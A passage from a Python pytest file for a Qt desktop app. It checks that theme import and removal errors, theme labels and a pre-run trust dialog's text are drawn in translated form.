        monkeypatch.setattr(seams.store, "remove", raises(ConfigFileError(WHY)))
        window._remove_theme("fog.json", "fog.json", Message("%1 has no name", "it"))
        assert "«it has no name»" in seams.questions[-2].lines
        assert seams.failure().endswith(DRAWN_WHY)

        monkeypatch.setattr(
            mainwindow, "read_theme", raises(themefile.ThemeRefused([WHY]))
        )
        window._import_theme_action.trigger()
        assert seams.failure().endswith(DRAWN_WHY)


def test_what_an_imported_theme_s_file_left_out_is_drawn_translated(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    file = write_json(tmp_path / "in.json", harbour())
    seams = ThemeSeams(tmp_path / "themes", to_open=str(file))
    window = own_theme_window(qtbot, built, seams)
    theme = read_theme(file)[0]
    monkeypatch.setattr(mainwindow, "read_theme", lambda _path: (theme, [WHY]))

    with marked():
        window._import_theme_action.trigger()

    assert message_of(window).endswith(DRAWN_WHY)


def test_what_the_trust_dialog_says_of_a_file_is_drawn_translated(
    qtbot, built, monkeypatch
) -> None:
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    asked: list[str] = []
    monkeypatch.setattr(
        window,
        "_ask_before_running",
        lambda _title, _heading, text, **_: asked.append(text),
    )

    with marked():
        window._confirm_dialog(
            Path("/srv/a"),
            "/usr/bin/npm",
            ("npm", "run", "dev"),
            (("dev", "vite"), (".env", Message("%1 is not shown", "it"))),
        )

    assert "dev: vite\n.env: «it is not shown»" in asked[0]


def test_a_theme_s_label_is_drawn_translated(qtbot, built, monkeypatch) -> None:
    label = Message("High contrast (%1)", "light")
    named = dataclasses.replace(THEMES[DEFAULT_THEME], label=label)
    monkeypatch.setattr(mainwindow, "THEMES", {**THEMES, DEFAULT_THEME: named})

    with marked():
        window, _ = window_for(qtbot, built, [], FakeProbe())

    assert "«High contrast (light)»" in theme_entries(window)


def test_a_theme_with_nowhere_to_go_is_refused_translated(qtbot, built) -> None:
    window, _ = window_for(qtbot, built, [], FakeProbe())

    with marked(), pytest.raises(ConfigFileError) as refused:
        window.add_theme(theme_of(harbour()))

    with marked():
        assert drawn(why(refused.value)) == "«there is no folder to keep it in»"
